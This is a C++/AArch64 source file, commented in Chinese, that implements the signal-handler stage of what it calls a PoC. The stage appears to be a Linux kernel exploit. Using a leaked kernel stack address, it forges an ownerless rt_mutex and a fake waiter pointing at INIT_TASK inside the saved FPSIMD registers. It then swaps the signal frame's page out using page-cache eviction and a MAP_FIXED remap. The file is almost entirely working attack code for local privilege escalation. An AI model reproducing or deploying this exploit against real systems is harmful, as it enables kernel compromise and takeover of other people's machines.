#include "sig_handler.h"
#include <cstdint>
#include <cstring>
#include <unistd.h>
#include <atomic>
#include <fcntl.h>
#include <asm/sigcontext.h>
#include <sys/mman.h>
#include "../const.h"
#include "../tools.h"
#include <algorithm>
// 手写汇编入口：只剩「框架」，逻辑全在 l11_body 里
unsigned char mystack[0x10000] __attribute__((aligned(16)));
unsigned long handler_stack = (unsigned long)mystack + sizeof(mystack);
asm(
    R"(
        .text
        .global l11_tramp
    l11_tramp:
        mov x19, sp
        ldr x9, =handler_stack
        ldr x9, [x9]
        mov sp, x9
        bl  l11_body
        mov sp, x19
        mov x8, #139
        svc #0
        brk #0
    )"//brk不该走到，用于调试
);

// 在 ucontext 里找 fpsimd 记录
unsigned long *find_vregs(char *ucp) {
    for (int i = 0; i <= 0x800; i += 4) {
        unsigned int magic = 0;
        memcpy(&magic, ucp + i, 4);
        if (magic != FPSIMD_MAGIC) continue;
        return (unsigned long *)(ucp + i + VREGS_OFF);
    }
    pstr("[handler] 没找到fpsimd魔数\n");
    _exit(1);
}

extern "C" void l11_body(void*, void*, void *ucp) {
    //注意信号handler只能用自定义输出函数
    sigframe = (unsigned long)ucp - FRAME_OFF;
    if (check_mode) return;
    if (poc_verbose()) pstr("[原语1][DBG] H body enter\n");
    //铺伪waiter
    unsigned long *v = find_vregs((char*)ucp);
    std::fill_n(v, 512 / 8, 0xBAB1D011BAB1D011);//其余字节填魔数
    memcpy(v + WAITER_IDX, WAITER.data(), WAITER.size()*8);
    // 已泄漏 W 的内核栈顶时：在 vregs 里铺 fake rt_mutex + fake_w0（ALN ownerless 布局）
    // vregs 地址 = g_kstack_top - 0x4a0；fake_lock 在 +0x10，fake_w0 在 +0x40
    if (unsigned long top = g_kstack_top.load()) {
        unsigned long vaddr = top - 0x4a0;
        unsigned long fake_lock = vaddr + 0x10;
        unsigned long fake_w0 = vaddr + 0x40;
        // fake rt_mutex：合法 debug spinlock 的 wait_lock、预填 fake_w0、owner=NULL
        v[2] = 0xdead4ead00000000UL;  // raw_lock=0, magic=SPINLOCK_MAGIC
        v[3] = 0x00000000ffffffffUL;  // owner_cpu=-1
        v[4] = ~0UL;                  // owner=SPINLOCK_OWNER_INIT
        v[5] = fake_w0;               // waiters.rb_node
        v[6] = fake_w0;               // waiters.rb_leftmost
        v[7] = 0;                     // owner=NULL (ownerless)
        // fake_w0 (rt_mutex_waiter 0x58)：prio=0、major_prio=UINT32_MAX → 保持最左
        v[8] = 1;                     // tree_entry.parent_color: 黑色根
        v[9] = 0; v[10] = 0;
        v[11] = fake_w0 + 0x18;       // pi_tree_entry 自指
        v[12] = 0; v[13] = 0;
        v[14] = INIT_TASK;            // task
        v[15] = fake_lock;            // lock
        v[16] = 0xffffffffffffffffUL; // 0x40 major_prio=UINT32_MAX, 0x44=UINT32_MAX
        v[17] = 0;                    // prio = 0
        v[18] = 0;                    // deadline = 0
    }
    // 打掉低页：先丢文件页缓存，再用 MAP_FIXED 换掉映射
    auto fa = posix_fadvise(store_fd, 0x1000, 0x1000, POSIX_FADV_DONTNEED);
    if (fa != 0) {
        pstr("[handler] fadvise 失败 "); pstr(strerror(fa));
        _exit(1);
    }
    auto low = sigframe & ~0xFFFUL;
    void *r = mmap((void *)low, 0x1000, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_FIXED, store_fd, 0x1000);
    if (r == MAP_FAILED) {
        pstr("[handler] 低页 MAP_FIXED 失败 "); pstr(strerror(errno));
        _exit(1);
    }
    if (poc_verbose()) pstr("[原语1][DBG] H fill done set w_done\n");
    w_done = true;
    //这之后不能打印
}
